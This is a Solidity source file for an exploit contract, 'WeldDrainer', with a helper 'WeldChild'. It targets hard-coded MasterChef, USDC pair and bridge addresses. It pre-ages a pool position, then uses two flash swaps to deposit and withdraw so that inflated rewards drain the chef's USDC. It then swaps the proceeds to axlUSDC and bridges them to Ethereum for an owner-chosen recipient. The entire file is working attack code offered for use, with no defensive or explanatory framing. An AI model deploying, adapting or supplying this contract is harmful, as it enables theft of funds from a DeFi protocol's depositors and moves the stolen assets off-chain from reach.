// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IMasterChef {
    function deposit(uint256, uint256) external;
    function withdraw(uint256, uint256) external;
    function userInfo(uint256, address) external view returns (uint256, uint256, uint256, uint256, uint256);
    function pendingToken(uint256, address) external view returns (uint256);
}
interface IEqPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getAmountOut(uint256 amountIn, address tokenIn) external view returns (uint256);
}
interface ISquidRouter {
    function bridgeCall(string calldata bridgedTokenSymbol, uint256 amount, string calldata destinationChain, string calldata destinationAddress, bytes calldata payload, address gasRefundRecipient, bool enableExpress) external payable;
}

contract WeldChild {
    address constant CHEF = 0xAbF3edbDf79dAfBBd9AaDBe2efEC078E557762D7;
    address constant USDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    constructor() {
        IERC20(USDC).approve(CHEF, type(uint256).max);
    }
    function preAge() external { IMasterChef(CHEF).deposit(30, 0); }
    function depositWithdraw(uint256 X, address to) external {
        IMasterChef(CHEF).deposit(30, X);
        IMasterChef(CHEF).withdraw(30, X);
        uint256 b = IERC20(USDC).balanceOf(address(this));
        IERC20(USDC).transfer(to, b);
    }
}

contract WeldDrainer {
    address constant CHEF = 0xAbF3edbDf79dAfBBd9AaDBe2efEC078E557762D7;
    address constant USDC = 0xfA9343C3897324496A05fC75abeD6bAC29f8A40f;
    address constant PAIR = 0xB65D7381686A7829dC238AbF785BB2dEE313fB20;
    address constant AXLUSDC = 0xEB466342C4d449BC9f53A865D5Cb90586f405215;
    address constant AXLPAIR = 0x7a08708E06A118F2B22C9000A990155bdEdC31d1;
    address constant SQUID = 0xce16F69375520ab01377ce7B88f5BA8C48F8D666;
    address constant SQUID_ETH = 0xce16F69375520ab01377ce7B88f5BA8C48F8D666;

    address public owner;
    address public child;
    uint256 public t0;
    bool public preAged;
    uint256 public mode;

    event PreAged(uint256 t0, address child);
    event Drained(uint256 usdcProfit);
    event Exited(uint256 axlOut);
    event Bridged(uint256 amount, address recipient);

    modifier onlyOwner() { require(msg.sender == owner, "owner"); _; }

    constructor() { owner = msg.sender; }

    function preAge() external onlyOwner {
        require(!preAged, "preaged");
        WeldChild c = new WeldChild();
        child = address(c);
        c.preAge();
        IMasterChef(CHEF).deposit(30, 0);
        t0 = block.timestamp;
        preAged = true;
        emit PreAged(t0, child);
    }

    function executeAtMaturity() external onlyOwner {
        require(preAged, "not preaged");
        (, , , uint256 nextHarvest, uint256 lastUpdate) = IMasterChef(CHEF).userInfo(30, address(this));
        require(block.timestamp >= nextHarvest, "not mature");
        uint256 daysElapsed = (block.timestamp - lastUpdate) / 86400;
        require(daysElapsed >= 31, "days");
        uint256 B = IERC20(USDC).balanceOf(CHEF);
        require(B > 10, "empty");
        uint256 totalP = ((B - 1) * 10000) / daysElapsed;
        uint256 X1 = totalP / 2;
        uint256 pending1 = (X1 * daysElapsed) / 10000;
        uint256 B1 = B - pending1;
        uint256 X2 = ((B1 - 1) * 10000 + daysElapsed - 1) / daysElapsed;
        uint256 pairBal = IERC20(USDC).balanceOf(PAIR);
        require(X1 < pairBal && X2 < pairBal, "liq");
        uint256 before = IERC20(USDC).balanceOf(address(this));
        mode = 1;
        IEqPair(PAIR).swap(0, X1, address(this), abi.encode(uint256(1), X1));
        mode = 2;
        IEqPair(PAIR).swap(0, X2, address(this), abi.encode(uint256(2), X2));
        emit Drained(IERC20(USDC).balanceOf(address(this)) - before);
    }

    function exitToAxlUSDC() external onlyOwner {
        uint256 amt = IERC20(USDC).balanceOf(address(this));
        require(amt > 0, "no usdc");
        uint256 out = IEqPair(AXLPAIR).getAmountOut(amt, USDC);
        IERC20(USDC).transfer(AXLPAIR, amt);
        mode = 3;
        IEqPair(AXLPAIR).swap(out, 0, address(this), abi.encode(uint256(3)));
        emit Exited(out);
    }

    function bridgeToEthereum(address recipient, uint256 fee) external payable onlyOwner {
        require(msg.value == fee, "fee");
        uint256 amt = IERC20(AXLUSDC).balanceOf(address(this));
        require(amt > 0, "no axl");
        IERC20(AXLUSDC).approve(SQUID, amt);
        bytes memory payload = abi.encode(recipient, bytes32(uint256(0)));
        ISquidRouter(SQUID).bridgeCall{value: fee}(
            "axlUSDC", amt, "Ethereum", "0xce16F69375520ab01377ce7B88f5BA8C48F8D666", payload, recipient, false
        );
        emit Bridged(amt, recipient);
    }

    function hook(address, uint256, uint256, bytes calldata data) external {
        if (msg.sender == AXLPAIR) {
            require(mode == 3, "mode");
            return;
        }
        require(msg.sender == PAIR, "pair");
        (uint256 m, uint256 X) = abi.decode(data, (uint256, uint256));
        if (m == 1) {
            IERC20(USDC).approve(CHEF, type(uint256).max);
            IMasterChef(CHEF).deposit(30, X);
            IMasterChef(CHEF).withdraw(30, X);
        } else {
            IERC20(USDC).transfer(child, X);
            WeldChild(child).depositWithdraw(X, address(this));
        }
        uint256 bal = IERC20(USDC).balanceOf(address(this));
        uint256 repay = X + (X * 4) / 10000 + 1;
        IERC20(USDC).transfer(PAIR, repay);
        require(bal >= repay, "repay");
    }
}
